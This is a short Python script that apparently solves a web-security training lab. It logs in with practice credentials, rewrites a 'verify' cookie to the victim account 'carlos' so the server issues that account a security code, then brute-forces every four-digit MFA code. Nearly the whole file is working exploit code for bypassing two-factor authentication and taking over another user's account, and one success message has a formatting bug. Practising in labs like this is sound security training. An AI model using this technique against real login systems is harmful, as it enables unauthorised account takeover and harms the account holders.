"""
Task: this lab has a mfa flaw which allows to change the username in header and attempt for security code bruteforce
First login with valid user creds than after post request send a get request with updated target username so that server generates a 
security code for the target account, then later bruteforcee the target acoount security code with update header cookie value
"""
import requests

session = requests.session()
url = 'https://0a85001a0455e61f8994862e00b700e8.web-security-academy.net/login'

payload = {
    'username': 'wiener',
    'password': 'peter'
}
response = session.post(url, data=payload, allow_redirects=False)
session.cookies['verify']='carlos'
print(session.cookies.get_dict())
response = session.get(url, data=payload, allow_redirects=False)
print(response.headers)
for code in range(0, 10000):
    payload = {
        'mfa-code': f"{code:04d}"
    }
    redirect_url='https://0a85001a0455e61f8994862e00b700e8.web-security-academy.net/login2'
    mfa_response = session.post(redirect_url, data=payload)
    
    if "Incorrect security code" not in mfa_response.text:
        print("[*] Login successful, {code}")
        break
    else:
        print(f"[*] Trying {code:04d}")